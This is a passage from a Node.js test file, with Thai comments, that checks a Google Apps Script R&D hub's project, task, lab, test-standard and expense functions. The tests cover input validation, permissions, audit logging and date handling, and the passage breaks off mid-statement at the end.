  assert.ok(/'สิทธิ์เสริม'\]/.test(code.slice(code.indexOf("var USERS_HEAD"), code.indexOf("var USERS_HEAD") + 300)) && gas.USERS_HEAD.slice(0, 9).join("|") === ["อีเมล", "ชื่อ-นามสกุล", "บทบาท", "ใช้งาน", "PIN", "SALT", "FAILED", "LOCKED", "รูป"].join("|"), "สิทธิ์เสริมต่อท้าย คอลัมน์ 1-9 ไม่ขยับ");
}

// ═══ R&D Hub: บั๊กที่ผู้ตรวจพบ — ต้องไม่กลับมา (ใช้ context ใหม่ ไม่ปนกับบล็อกก่อนหน้า) ═══
{
  const g = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), g);
  const heads = { [g.SHEET_RDPROJ]: g.RDPROJ_HEAD, [g.SHEET_RDTASK]: g.RDTASK_HEAD, [g.SHEET_RDLAB]: g.RDLAB_HEAD, [g.SHEET_RDLOG]: g.RDLOG_HEAD };
  const fk = {}, audits = [];
  const fake = (n) => fk[n] || (fk[n] = { rows: [], head: heads[n],
    getLastRow() { return this.rows.length + 1; },
    getRange(r, c, nr, nc) { const me = this; return { setNumberFormat() {}, getValues: () => me.rows.slice(r - 2, r - 2 + nr).map((x) => x.slice()), setValues: (v) => { v.forEach((x, i) => { me.rows[r - 2 + i] = x.slice(); }); } }; },
    appendRow(x) { this.rows.push(x.slice()); } });
  const objs = (n) => (fk[n] ? fk[n].rows.map((r) => Object.fromEntries(fk[n].head.map((h, i) => [h, r[i]]))) : []);
  let user = { name: "หัวหน้า", email: "r@x", role: "TECH", perms: "RD" }, today = "2026-10-19";
  g.requireAuth_ = () => Object.assign({}, user);
  g.partSheet_ = () => ""; g.sheet_ = (n) => fake(n); g.partsRead_ = (n) => objs(n);
  g.writeAudit_ = (a, id, d) => audits.push({ a, id, d: JSON.parse(JSON.stringify(d || [])) });
  g.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) }; g.SpreadsheetApp = { flush() {} };
  g.CacheService = { getScriptCache: () => ({ get: () => null, put() {}, remove() {} }) };
  g.rdToday_ = () => today;
  g.usersNow_ = () => ({ "r@x": { name: user.name, role: "TECH", perms: "RD", active: true } });
  const J = (o) => JSON.parse(JSON.stringify(o));
  const P = (o) => J(g.apiRdSaveProject("t", Object.assign({ name: "p", type: "สินค้าใหม่", owner: "หัวหน้า" }, o)));
  const T = (o) => J(g.apiRdSaveTask("t", Object.assign({ name: "t" }, o)));

  // รหัสที่ 100 ต้องไม่ซ้ำ (เดิม pad ตัดหลักท้ายเป็น "00")
  const ids = []; for (let i = 0; i < 102; i++) ids.push(P({})["รหัสโปรเจค"]);
  assert.strictEqual(new Set(ids).size, 102, "รหัสโปรเจค 102 ตัวต้องไม่ซ้ำ");
  assert.strictEqual(ids[99], "RD-P-26-100");
  const p1 = ids[0], p2 = ids[1];

  // ปีนอก 2000–2100 ถูกปฏิเสธ (9999-12-31 ทำ Gantt ค้าง 5 วินาที)
  ["9999-12-31", "0000-01-01", "0050-06-15", "2206-01-01"].forEach((d) => assert.throws(() => g.rdDate_(d, "วัน"), /2000–2100/, d));
  assert.strictEqual(g.rdDate_("2100-12-31", "วัน"), "2100-12-31");

  // งานรอกันเป็นวงกลม / ข้ามโปรเจค
  const a = T({ project: p1 })["รหัสงาน"], b = T({ project: p1, after: a })["รหัสงาน"], c = T({ project: p1, after: b })["รหัสงาน"];
  assert.throws(() => T({ id: a, project: p1, after: c }), /วงกลม/, "A→C→B→A");
  assert.throws(() => T({ id: a, project: p1, after: b }), /วงกลม/, "A↔B");
  const other = T({ project: p2 })["รหัสงาน"];
  assert.throws(() => T({ id: a, project: p2, after: other }), /ไม่อยู่ในโปรเจคนี้/, "แก้งานเดิมต้องตรวจกับโปรเจคเดิมของแถว ไม่ใช่ค่าจากหน้าเว็บ");
  assert.strictEqual(J(objs(g.SHEET_RDTASK).find((o) => o["รหัสงาน"] === a))["รหัสโปรเจค"], p1);

  // ข้อความ: ขึ้นบรรทัดใหม่ในรายการทดสอบต้องอยู่ · อักขระล่องหนไม่ผ่าน "ต้องระบุ" · object/ตัวเลขแปลก ๆ ถูกปฏิเสธ
  const L = J(g.apiRdSaveLab("t", { tests: "ความแข็ง\n  หดตัว  \n\n\n\nแรงดึง", lab: "Lab", kind: "ภายนอก" }));
  assert.strictEqual(L["รายการทดสอบ"], "ความแข็ง\nหดตัว\n\nแรงดึง", "ขึ้นบรรทัดใหม่ต้องคงอยู่ ช่องว่างซ้ำถูกบีบ");
  ["\u200B", "\u2800", "\u3164", "\uFEFF"].forEach((z) => assert.throws(() => g.rdText_(z, 9, "ชื่อ", true), /ต้องระบุ/));
  assert.throws(() => g.rdText_({ a: 1 }, 9, "ชื่อ"), /ไม่ถูกต้อง/);
  [true, [5], "0x10", " ", "1e3", "0b11"].forEach((v) => assert.throws(() => g.rdNum_(v, 0, 100, "%"), /ตัวเลข/, String(v)));
  assert.strictEqual(g.rdNum_("12.5", 0, 100, "%"), 12.5);
  assert.throws(() => g.apiRdSaveLab("t", { id: L["รหัสตัวอย่าง"], tests: "x", lab: "l", redo: L["รหัสตัวอย่าง"] }), /ตัวเอง/);

  // บันทึกซ้ำชื่อที่ขึ้นต้น = ต้องไม่ลง Audit (เดิมลงทุกครั้งเพราะเทียบก่อน deFormula_)
  const pf = P({ name: "=1+1" })["รหัสโปรเจค"], n0 = audits.length;
  for (let i = 0; i < 3; i++) P({ id: pf, name: "=1+1" });
  assert.strictEqual(audits.length, n0, "ไม่มีอะไรเปลี่ยน = ไม่มีรอยใน Audit");

  // RD-Log เก็บค่าเดิม→ใหม่ครบ แม้ยาวกว่าที่ Audit ตัด (300)
  const long = "ก".repeat(480), pl = P({ note: long })["รหัสโปรเจค"];
  P({ id: pl, note: "สั้น" });
  const lastLog = objs(g.SHEET_RDLOG).pop();
  assert.ok(lastLog["รายละเอียด"].includes(long), "ค่าเดิมยาว 480 ตัวต้องอยู่ครบใน RD-Log");

  // เตือน: ไม่รู้ชื่อ = ไม่เตือน · งานไม่ระบุผู้รับผิดชอบ = ของเจ้าของโปรเจค
  today = "2026-10-19";
  const po = P({ owner: "หัวหน้า" })["รหัสโปรเจค"];
  T({ project: po, name: "ไม่มีเจ้าของ", due: "2026-10-01", status: "กำลังทำ" });
  assert.ok(g.apiRdAlerts("t").some((x) => /ไม่มีเจ้าของ/.test(x.th)), "งานไม่ระบุผู้รับผิดชอบต้องเตือนเจ้าของโปรเจค");
  user = { name: "", email: "r@x", role: "TECH", perms: "RD" };
  assert.deepStrictEqual(J(g.apiRdAlerts("t")), [], "บัญชีที่ไม่มีชื่อต้องไม่ถูกเตือนงานของทุกคน");
  user = { name: "คนอื่น", email: "r@x", role: "TECH", perms: "RD" };
  assert.ok(!g.apiRdAlerts("t").some((x) => /ไม่มีเจ้าของ/.test(x.th)), "คนอื่นไม่โดนเตือนงานของโปรเจคที่ไม่ใช่ของตน");

  // เรียงรหัสแบบตัวเลข
  assert.deepStrictEqual(["RD-P-26-100", "RD-P-26-99", "RD-P-26-02"].sort(g.rdOrder_), ["RD-P-26-02", "RD-P-26-99", "RD-P-26-100"]);

  /* Sheets แปลง "2026-02-13" เป็น Date เองเมื่อเซลล์ไม่ได้เป็นข้อความ → google.script.run คืน null ทั้งก้อน
     (เจอจริง: หน้า R&D ขึ้น "Cannot read properties of null (reading 'level')") — ฝั่ง server ต้องแปลงกลับเป็นข้อความ */
  g.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
  g.Utilities = { formatDate: (d, tz, f) => { const x = d.toLocaleString("sv-SE", { timeZone: tz }); return f === "yyyy-MM-dd" ? x.slice(0, 10) : x.slice(11, 19); } };
  const pd = P({ name: "มีวันที่", start: "2026-02-13", due: "2026-04-20" })["รหัสโปรเจค"];
  const row = fk[g.SHEET_RDPROJ].rows.find((r) => r[0] === pd);
  row[7] = new Date("2026-02-12T17:00:00Z");              // 2026-02-13 00:00 เวลาไทย
  row[11] = new Date("2026-10-19T03:20:00Z");             // มีเวลา
  const hasDate = (o) => JSON.stringify(o, (k, v) => (Object.prototype.toString.call(v) === "[object Date]" ? "DATE!" : v)).includes("DATE!");
  const board = g.apiRdBoard("t");
  assert.ok(!hasDate(board), "ผลที่คืนหน้าเว็บต้องไม่มี Date (Date ทำให้ทั้งก้อนเป็น null)");
  const got = board.projects.find((o) => o["รหัสโปรเจค"] === pd);
  assert.strictEqual(got["วันเริ่ม"], "2026-02-13");
  assert.strictEqual(got["สร้างเมื่อ"], "2026-10-19T03:20:00.000Z");
  const nAud = audits.length;
  P({ id: pd, name: "มีวันที่", start: "2026-02-13", due: "2026-04-20" });
  assert.strictEqual(audits.length, nAud, "แถวที่ Sheets แปลงเป็น Date ไว้ บันทึกซ้ำโดยไม่เปลี่ยนต้องไม่ลง Audit");

  // เครื่องคำนวณ: แถว null / ตัวเลขล้น / batch เป็น true
  const app = fs.readFileSync("gas/app.html", "utf8");
  /* HtmlService ตัดข้อความตั้งแต่ // ในสตริงที่ใส่ใน T("…")/tt("…") ทิ้งทั้งบรรทัดที่เหลือ → SyntaxError หน้าขาวทุกเครื่อง
     (เกิดจริงตอน deploy @150: "ลิงก์รายงาน (https://)") — เขียน \/\/ หรือเลี่ยงไปเลย */
  const bad = app.split("\n").map((l, i) => [i + 1, l]).filter(([, l]) => /\b(?:T|tt)\("[^"\n]*\/\/[^"\n]*"/.test(l));
  assert.deepStrictEqual(bad.map((x) => x[0]), [], "มี // ในสตริงข้อความ: บรรทัด " + bad.map((x) => x[0]));
  /* สแลชสองตัวติดกันที่ไม่ใช่คอมเมนต์ (ไม่มีช่องว่างนำหน้า) เช่นใน regex /^https:\/\//  ถูกตัดทิ้งตอนส่งออก → JS พัง
     ยกเว้นบรรทัดที่เป็น URL ในสตริงล้วนๆ (const X = "https://…") */
  const risky = app.split("\n").map((l, i) => [i + 1, l]).filter(([, l]) => /[^\s:]\/\//.test(l) || (/:\/\//.test(l) && !/^\s*(?:const|let|var)\s+\w+\s*=\s*["'][^"'`]*["']/.test(l) && !/^\s*\/[*/]/.test(l) && !/\s\/\//.test(l.split("://")[0])));
  assert.deepStrictEqual(risky.map((x) => x[0]), [], "มี // ที่ไม่ใช่คอมเมนต์: บรรทัด " + risky.map((x) => x[0]));
  const { recipeCalc } = vm.runInNewContext("(function(){" + app.match(/function recipeCalc\([\s\S]*?\n\}\n/)[0] + "return {recipeCalc};})()");
  assert.strictEqual(recipeCalc({ mode: "phr", lines: [null, { value: 5 }] }).ok, true, "แถว null ต้องไม่ทำให้พัง");
  assert.strictEqual(recipeCalc({ mode: "phr", lines: [{ value: "1e308" }, { value: "1e308" }] }).ok, false, "ผลรวมล้น = ปฏิเสธ");
  assert.strictEqual(recipeCalc({ mode: "phr", batchKg: true, lines: [{ value: 5 }] }).totalKg, null);
  assert.strictEqual(recipeCalc({ mode: "phr", batchKg: "1e999", lines: [{ value: 5 }] }).totalKg, null);
}

// ═══ R&D: นำเข้าแผนงานเดิมจาก Excel (rdImportPlan) ═══
if (fs.existsSync("gas/RdImportPlan.gs")) {
  const g = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8") + "\n" + fs.readFileSync("gas/RdImportPlan.gs", "utf8"), g);
  const heads = { [g.SHEET_RDPROJ]: g.RDPROJ_HEAD, [g.SHEET_RDTASK]: g.RDTASK_HEAD, [g.SHEET_RDLAB]: g.RDLAB_HEAD, [g.SHEET_RDLOG]: g.RDLOG_HEAD };
  const fk = {}, audits = [];
  const fake = (n) => fk[n] || (fk[n] = { rows: [], head: heads[n],
    getLastRow() { return this.rows.length + 1; },
    getRange(r, c, nr, nc) { const me = this; return { setNumberFormat() {}, getValues: () => me.rows.slice(r - 2, r - 2 + nr).map((x) => x.slice()), setValues: (v) => { v.forEach((x, i) => { me.rows[r - 2 + i] = x.slice(); }); } }; },
    appendRow(x) { this.rows.push(x.slice()); } });
  const objs = (n) => (fk[n] ? fk[n].rows.map((r) => Object.fromEntries(fk[n].head.map((h, i) => [h, r[i]]))) : []);
  g.partSheet_ = () => ""; g.sheet_ = (n) => fake(n); g.partsRead_ = (n) => objs(n);
  g.writeAudit_ = (a, id, d, w) => audits.push({ a, id, w });
  g.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) }; g.SpreadsheetApp = { flush() {} };
  g.CacheService = { getScriptCache: () => ({ get: () => null, put() {}, remove() {} }) };
  g.rdToday_ = () => "2026-10-19"; g.Logger = { log() {} };
  const sess = (a) => ({ getActiveUser: () => ({ getEmail: () => a }), getEffectiveUser: () => ({ getEmail: () => "owner@x" }) });

  g.Session = sess(""); assert.throws(() => g.rdImportPlan(), /เฉพาะเจ้าของสคริปต์/, "ผู้ไม่ล็อกอินเรียกตัวนำเข้าไม่ได้");
  g.Session = sess("someone@x"); assert.throws(() => g.rdImportPlan(), /เฉพาะเจ้าของสคริปต์/);
  assert.strictEqual(fk[g.SHEET_RDPROJ], undefined, "ถูกปฏิเสธแล้วต้องไม่แตะชีต");

  g.Session = sess("owner@x");
  const rep = g.rdImportPlan();
  assert.strictEqual(objs(g.SHEET_RDPROJ).length, 2);
  assert.strictEqual(objs(g.SHEET_RDTASK).length, 25, "9 + 16 งานตามไฟล์ Excel");
  assert.ok(objs(g.SHEET_RDTASK).every((t) => ["เสร็จ", "ติดขัด", "กำลังทำ"].includes(t["สถานะ"]) && (t["สถานะ"] !== "เสร็จ" || t["ความคืบหน้า (%)"] === 100)));
  assert.ok(objs(g.SHEET_RDTASK).every((t) => !t["วันเริ่ม"] || /^20\d\d-\d\d-\d\d$/.test(t["วันเริ่ม"])));
  assert.strictEqual(objs(g.SHEET_RDTASK).filter((t) => !t["วันเริ่ม"]).length, 3, "3 งานในไฟล์ไม่มีวันที่ — นำเข้าตามจริง ไม่เดาวัน");
  assert.ok(audits.length >= 27 && audits.every((a) => /นำเข้าจาก Excel/.test(a.w)), "ทุกแถวลง Audit โดยระบุว่านำเข้า");
  assert.ok(/นำเข้า RD-P-26-01/.test(rep));
  const before = fk[g.SHEET_RDTASK].rows.length;
  assert.ok(/ข้าม \(มีแล้ว/.test(g.rdImportPlan()), "รันซ้ำต้องข้าม");
  assert.strictEqual(fk[g.SHEET_RDTASK].rows.length, before, "รันซ้ำต้องไม่สร้างซ้ำ");
}

// ═══ R&D: ทะเบียนมาตรฐานการทดสอบ (เลือกในใบส่ง Lab · กดอ่านรายละเอียด) ═══
{
  const g = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), g);
  const heads = { [g.SHEET_RDPROJ]: g.RDPROJ_HEAD, [g.SHEET_RDTASK]: g.RDTASK_HEAD, [g.SHEET_RDLAB]: g.RDLAB_HEAD, [g.SHEET_RDLOG]: g.RDLOG_HEAD, [g.SHEET_RDSTD]: g.RDSTD_HEAD };
  const fk = {}, audits = [];
  const fake = (n) => fk[n] || (fk[n] = { rows: [], head: heads[n],
    getLastRow() { return this.rows.length + 1; },
    getRange(r, c, nr, nc) { const me = this; return { setNumberFormat() {}, getValues: () => me.rows.slice(r - 2, r - 2 + nr).map((x) => x.slice()), setValues: (v) => { v.forEach((x, i) => { me.rows[r - 2 + i] = x.slice(); }); } }; },
    appendRow(x) { this.rows.push(x.slice()); } });
  const objs = (n) => (fk[n] ? fk[n].rows.map((r) => Object.fromEntries(fk[n].head.map((h, i) => [h, r[i]]))) : []);
  let user = { name: "หัวหน้า", email: "r@x", role: "TECH", perms: "RD" };
  g.requireAuth_ = () => Object.assign({}, user);
  g.partSheet_ = () => ""; g.sheet_ = (n) => fake(n); g.partsRead_ = (n) => objs(n);
  g.writeAudit_ = (a, id, d) => audits.push({ a, id, d: JSON.parse(JSON.stringify(d || [])) });
  g.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) }; g.SpreadsheetApp = { flush() {} };
  g.CacheService = { getScriptCache: () => ({ get: () => null, put() {}, remove() {} }) };
  g.rdToday_ = () => "2026-10-19";
  g.usersNow_ = () => ({ "r@x": { name: "หัวหน้า", role: "TECH", perms: "RD", active: true } });
  const J = (o) => JSON.parse(JSON.stringify(o));
  const S = (o) => J(g.apiRdSaveStd("t", o));

  // เพิ่ม · อ่านผ่านกระดาน
  const a = S({ code: "ASTM X-1", name: "ตัวอย่างมาตรฐาน", tests: "ความแข็ง\n  ความหนา", criteria: "ไม่น้อยกว่า 10", equip: "Shore D", method: "ตามเอกสาร" });
  assert.strictEqual(a["รหัสมาตรฐาน"], "ASTM X-1");
  assert.strictEqual(a["หัวข้อทดสอบ"], "ความแข็ง\nความหนา", "ขึ้นบรรทัดใหม่ต้องอยู่");
  assert.strictEqual(a["สถานะ"], "ใช้งาน");
  assert.strictEqual(a["สร้างโดย"], "หัวหน้า");
  assert.deepStrictEqual(J(g.apiRdBoard("t").stds).map((x) => x["รหัสมาตรฐาน"]), ["ASTM X-1"]);
  assert.strictEqual(audits.length, 1);

  // รหัสซ้ำ (ไม่สนตัวพิมพ์) · ตัวคั่นต้องห้าม · ช่องบังคับ
  assert.throws(() => S({ code: "astm x-1", name: "ซ้ำ", tests: "x" }), /มีรหัสมาตรฐาน/);
  ["A,B", "A;B", "A|B"].forEach((c) => assert.throws(() => S({ code: c, name: "n", tests: "t" }), /ห้ามมีเครื่องหมาย/));
  assert.throws(() => S({ code: "X", name: "", tests: "t" }), /ต้องระบุ/);
  assert.throws(() => S({ code: "X", name: "n", tests: "" }), /ต้องระบุ/);
  assert.throws(() => S({ code: "X", name: "n", tests: "t", url: "http://x" }), /https/);
  assert.strictEqual(fk[g.SHEET_RDSTD].rows.length, 1, "ที่ถูกปฏิเสธต้องไม่เขียนชีต");

  // แก้: รหัสแก้ไม่ได้ · ผู้สร้างเดิมคงอยู่ · Audit เก็บเฉพาะช่องที่เปลี่ยน
  user = { name: "คนอื่น", email: "o@x", role: "TECH", perms: "RD" };
  const n0 = audits.length;
  const b = S({ id: "ASTM X-1", code: "ตั้งใจเปลี่ยนรหัส", name: "ตัวอย่างมาตรฐาน", tests: "ความแข็ง\nความหนา", criteria: "ไม่น้อยกว่า 12", equip: "Shore D", method: "ตามเอกสาร" });
  assert.strictEqual(b["รหัสมาตรฐาน"], "ASTM X-1", "รหัสต้องไม่เปลี่ยนตอนแก้");
  assert.strictEqual(b["สร้างโดย"], "หัวหน้า");
  const au = audits.slice(n0);
  assert.deepStrictEqual(au[0].d.map((x) => [x.field, x.oldValue, x.newValue]), [["เกณฑ์", "ไม่น้อยกว่า 10", "ไม่น้อยกว่า 12"]], "เกณฑ์เปลี่ยนต้องตามรอยได้ค่าเดิม→ใหม่");
  assert.throws(() => S({ id: "ไม่มี", name: "n", tests: "t" }), /ไม่พบรายการ/);

  // ใบส่ง Lab เลือกมาตรฐานได้: ต้องมีในทะเบียน · ไม่ซ้ำ · จัดรูปแบบ
  user = { name: "หัวหน้า", email: "r@x", role: "TECH", perms: "RD" };
  S({ code: "ISO Y-2", name: "อีกมาตรฐาน", tests: "แรงดึง" });
  const L = J(g.apiRdSaveLab("t", { tests: "ทดสอบ", lab: "Lab", stds: " ASTM X-1 ,ISO Y-2,ASTM X-1 " }));
  assert.strictEqual(L["มาตรฐาน"], "ASTM X-1, ISO Y-2");
  assert.throws(() => g.apiRdSaveLab("t", { tests: "ทดสอบ", lab: "Lab", stds: "ASTM X-1, ไม่มีในทะเบียน" }), /ไม่พบมาตรฐาน ไม่มีในทะเบียน/);
  assert.strictEqual(objs(g.SHEET_RDLAB).length, 1, "มาตรฐานที่ไม่มีจริงต้องไม่ทำให้บันทึกใบ");
  assert.strictEqual(J(g.apiRdSaveLab("t", { tests: "ไม่ระบุมาตรฐาน", lab: "Lab" }))["มาตรฐาน"], "", "ไม่เลือกมาตรฐานก็บันทึกได้");
  const L2 = J(g.apiRdSaveLab("t", { id: L["รหัสตัวอย่าง"], tests: "ทดสอบ", lab: "Lab", stds: "ISO Y-2" }));
  assert.strictEqual(L2["มาตรฐาน"], "ISO Y-2", "แก้ใบเดิมเปลี่ยนมาตรฐานได้");
  assert.ok(audits.some((x) => x.d.some((d) => d.field === "มาตรฐาน")), "การเปลี่ยนมาตรฐานของใบลง Audit");

  // เลิกใช้ = ไม่ลบ · ใบเก่ายังอ้างได้
  assert.strictEqual(S({ id: "ISO Y-2", name: "อีกมาตรฐาน", tests: "แรงดึง", status: "เลิกใช้" })["สถานะ"], "เลิกใช้");
  assert.ok(J(g.apiRdBoard("t").stds).some((x) => x["รหัสมาตรฐาน"] === "ISO Y-2"), "เลิกใช้แล้วยังอยู่ในทะเบียน");

  // สิทธิ์: ดูอย่างเดียว/ไม่มีสิทธิ์ เขียนไม่ได้ · ดูได้เฉพาะผู้มีสิทธิ์
  user = { name: "ผู้บริหาร", email: "b@x", role: "ENG", perms: "RDVIEW" };
  assert.throws(() => S({ code: "Z", name: "n", tests: "t" }), /ดูข้อมูล R&D ได้อย่างเดียว/);
  assert.ok(Array.isArray(g.apiRdBoard("t").stds), "ผู้บริหารเห็นทะเบียนมาตรฐานได้");
  user = { name: "ช่าง", email: "t@x", role: "TECH", perms: "" };
  assert.throws(() => S({ code: "Z", name: "n", tests: "t" }), /ไม่มีสิทธิ์/);
  assert.throws(() => g.apiRdBoard("t"), /ไม่มีสิทธิ์/);

  // หน้าเว็บ: แท็บ · ฟอร์ม · ชิป · ช่องติ๊ก
  const app = fs.readFileSync("gas/app.html", "utf8"), idx = fs.readFileSync("gas/index.html", "utf8");
  assert.ok(idx.includes('data-rdsub="std"'), "แท็บมาตรฐานทดสอบ");
  assert.ok(app.includes("function rdStdHtml()") && app.includes('RD.sub === "std" ? rdStdHtml()'));
  assert.ok(app.includes('apiRdSaveStd') && app.includes('name="stds"') && app.includes("data-rdstd"));
  assert.ok(/stds: "มาตรฐาน"/.test(app), "ฟอร์ม Lab ผูกคอลัมน์ มาตรฐาน");
}

// ═══ R&D: สมุดค่าใช้จ่ายโปรเจค/งานย่อย ═══
{
  const g = {};
  vm.runInNewContext(fs.readFileSync("gas/Code.gs", "utf8"), g);
  const heads = { [g.SHEET_RDPROJ]: g.RDPROJ_HEAD, [g.SHEET_RDTASK]: g.RDTASK_HEAD, [g.SHEET_RDLAB]: g.RDLAB_HEAD, [g.SHEET_RDLOG]: g.RDLOG_HEAD, [g.SHEET_RDEXP]: g.RDEXP_HEAD };
  const fk = {}, audits = [];
  const fake = (n) => fk[n] || (fk[n] = { rows: [], head: heads[n],
    getLastRow() { return this.rows.length + 1; },
    getRange(r, c, nr, nc) { const me = this; return { setNumberFormat() {}, getValues: () => me.rows.slice(r - 2, r - 2 + nr).map((x) => x.slice()), setValues: (v) => { v.forEach((x, i) => { me.rows[r - 2 + i] = x.slice(); }); } }; },
    appendRow(x) { this.rows.push(x.slice()); } });
  const objs = (n) => (fk[n] ? fk[n].rows.map((r) => Object.fromEntries(fk[n].head.map((h, i) => [h, r[i]]))) : []);
  let user = { name: "หัวหน้า", email: "r@x", role: "TECH", perms: "RD" }, today = "2026-10-19";
  g.requireAuth_ = () => Object.assign({}, user);
  g.partSheet_ = () => ""; g.sheet_ = (n) => fake(n); g.partsRead_ = (n) => objs(n);
  g.writeAudit_ = (a, id, d) => audits.push({ a, id, d: JSON.parse(JSON.stringify(d || [])) });
  g.LockService = { getScriptLock: () => ({ waitLock() {}, releaseLock() {} }) }; g.SpreadsheetApp = { flush() {} };
  g.CacheService = { getScriptCache: () => ({ get: () => null, put() {}, remove() {} }) };
  g.rdToday_ = () => today;
  g.usersNow_ = () => ({ "r@x": { name: "หัวหน้า", role: "TECH", perms: "RD", active: true } });
  const J = (o) => JSON.parse(JSON.stringify(o));
  const E = (o) => J(g.apiRdSaveExp("t", o));
  const p1 = J(g.apiRdSaveProject("t", { name: "โปรเจค 1", type: "สินค้าใหม่", owner: "หัวหน้า" }))["รหัสโปรเจค"];
  const p2 = J(g.apiRdSaveProject("t", { name: "โปรเจค 2", type: "สินค้าใหม่", owner: "หัวหน้า" }))["รหัสโปรเจค"];
  const t1 = J(g.apiRdSaveTask("t", { project: p1, name: "งานย่อย 1" }))["รหัสงาน"];
  const t2 = J(g.apiRdSaveTask("t", { project: p2, name: "งานของอีกโปรเจค" }))["รหัสงาน"];
  const base = { date: "2026-10-18", project: p1, task: t1, cat: "วัตถุดิบ", desc: "ซื้อ CaCO3", amount: "1500.555", ref: "PO-001" };

  // เพิ่ม: รหัส · ปัดสตางค์ · ผู้บันทึกมาจาก server
  const a = E(base);
  assert.strictEqual(a["รหัสรายการ"], "RD-E-2610-001");
  assert.strictEqual(a["จำนวนเงิน"], 1500.56, "ปัดเป็นสตางค์");
  assert.strictEqual(a["บันทึกโดย"], "หัวหน้า"); assert.strictEqual(a["สถานะ"], "ปกติ");
  assert.strictEqual(E(Object.assign({}, base, { task: "" }))["รหัสรายการ"], "RD-E-2610-002", "ไม่ระบุงานย่อย = ทั้งโปรเจค");

  // ตรวจค่า — ไม่ผ่านต้องไม่เขียนชีต
  const n = fk[g.SHEET_RDEXP].rows.length;
  const bad = (o, re, why) => assert.throws(() => E(Object.assign({}, base, o)), re, why);
  bad({ amount: "0" }, /จำนวนเงิน/); bad({ amount: "-5" }, /จำนวนเงิน/); bad({ amount: "" }, /ต้องระบุจำนวนเงิน/); bad({ amount: "abc" }, /จำนวนเงิน/); bad({ amount: "100000001" }, /จำนวนเงิน/);
  bad({ date: "" }, /ต้องระบุวันที่/); bad({ date: "2026-02-30" }, /ปปปป/); bad({ date: "9999-01-01" }, /2000–2100/);
  bad({ project: "RD-P-99-99" }, /ไม่พบโปรเจค/); bad({ project: "" }, /ต้องระบุ/);
  bad({ task: t2 }, /ไม่อยู่ในโปรเจคนี้/, "งานย่อยของโปรเจคอื่นผูกไม่ได้");
  bad({ cat: "ไม่มีหมวดนี้" }, /หมวด/); bad({ desc: "" }, /ต้องระบุ/); bad({ desc: "\u200B" }, /ต้องระบุ/);
  bad({ status: "ยกเลิก" }, /ยกเลิกไม่ได้/, "บันทึกใหม่เป็นยกเลิกไม่ได้");
  assert.strictEqual(fk[g.SHEET_RDEXP].rows.length, n, "ที่ถูกปฏิเสธต้องไม่เขียนชีต");

  // แก้: เปลี่ยนได้เฉพาะ เอกสารอ้างอิง/หมายเหตุ — ค่าอื่นที่ส่งมาถูกเมิน (ใช้ค่าเดิมในชีต)
  user = { name: "คนอื่น", email: "o@x", role: "TECH", perms: "RD" };
  const n0 = audits.length;
  const b = E({ id: a["รหัสรายการ"], date: "2020-01-01", project: p2, task: "", cat: "อื่น ๆ", desc: "ตั้งใจแก้", amount: 1, ref: "PO-001-แก้", note: "แนบใบเสร็จแล้ว" });
  assert.deepStrictEqual([b["วันที่"], b["รหัสโปรเจค"], b["รหัสงาน"], b["หมวด"], b["รายละเอียด"], b["จำนวนเงิน"]], ["2026-10-18", p1, t1, "วัตถุดิบ", "ซื้อ CaCO3", 1500.56], "ยอด/วันที่/โปรเจค/งาน/หมวด/รายละเอียด แก้ไม่ได้");
  assert.strictEqual(b["บันทึกโดย"], "หัวหน้า", "ผู้บันทึกเดิมไม่ถูกทับ");
  assert.deepStrictEqual(audits.slice(n0)[0].d.map((x) => x.field).sort(), ["หมายเหตุ", "เอกสารอ้างอิง"].sort(), "Audit เก็บเฉพาะช่องที่เปลี่ยนจริง");
  assert.throws(() => E({ id: "RD-E-2610-999", ref: "x" }), /ไม่พบรายการ/);

  // ยกเลิก: ต้องมีเหตุผล · เปิดกลับไม่ได้ · ไม่นับในยอด
  assert.throws(() => E({ id: a["รหัสรายการ"], status: "ยกเลิก", ref: "PO-001-แก้" }), /ต้องใส่เหตุผล/);
  const v = E({ id: a["รหัสรายการ"], status: "ยกเลิก", note: "ลงยอดผิด" });
  assert.strictEqual(v["สถานะ"], "ยกเลิก");
  assert.throws(() => E({ id: a["รหัสรายการ"], status: "ปกติ" }), /เปิดกลับไม่ได้/);

  // รหัสถัดไปรันต่อ แม้มีรายการยกเลิก
  assert.strictEqual(E(base)["รหัสรายการ"], "RD-E-2610-003");

  // Date จากชีตต้องถูกแปลงเป็นข้อความ (Date ส่งกลับหน้าเว็บไม่ได้)
  g.Session = { getScriptTimeZone: () => "Asia/Bangkok" };
  g.Utilities = { formatDate: (d, tz, f) => { const x = d.toLocaleString("sv-SE", { timeZone: tz }); return f === "yyyy-MM-dd" ? x.slice(0, 10) : x.slice(11, 19); } };
  fk[g.SHEET_RDEXP].rows[0][1] = new Date("2026-10-17T17:00:00Z");
  assert.strictEqual(J(g.apiRdBoard("t").exps)[0]["วันที่"], "2026-10-18");

  // สิทธิ์: ดูอย่างเดียวเขียนไม่ได้ แต่เห็นยอด · ไม่มีสิทธิ์ไม่เห็นอะไร
  user = { name: "ผู้บริหาร", email: "b@x", role: "ENG", perms: "RDVIEW" };
  assert.throws(() => E(base), /ดูข้อมูล R&D ได้อย่างเดียว/);
  assert.throws(() => E({ id: a["รหัสรายการ"], status: "ยกเลิก", note: "x" }), /ดูข้อมูล R&D ได้อย่างเดียว/);
  assert.ok(g.apiRdBoard("t").exps.length >= 3, "ผู้บริหารเห็นสมุดค่าใช้จ่าย");
  user = { name: "ช่าง", email: "t@x", role: "TECH", perms: "" };
  assert.throws(() => E(base), /ไม่มีสิทธิ์/); assert.throws(() => g.apiRdBoard("t"), /ไม่มีสิทธิ์/);

  // ฝั่งหน้าเว็บ: รวมยอดแบบสตางค์ (ฟังก์ชันบริสุทธิ์)
  const app = fs.readFileSync("gas/app.html", "utf8");
  const { rdCostSummary } = vm.runInNewContext("(function(){" + app.match(/function rdCostSummary\([\s\S]*?\n\}\n/)[0] + "return {rdCostSummary};})()");
  const sum = J(rdCostSummary(
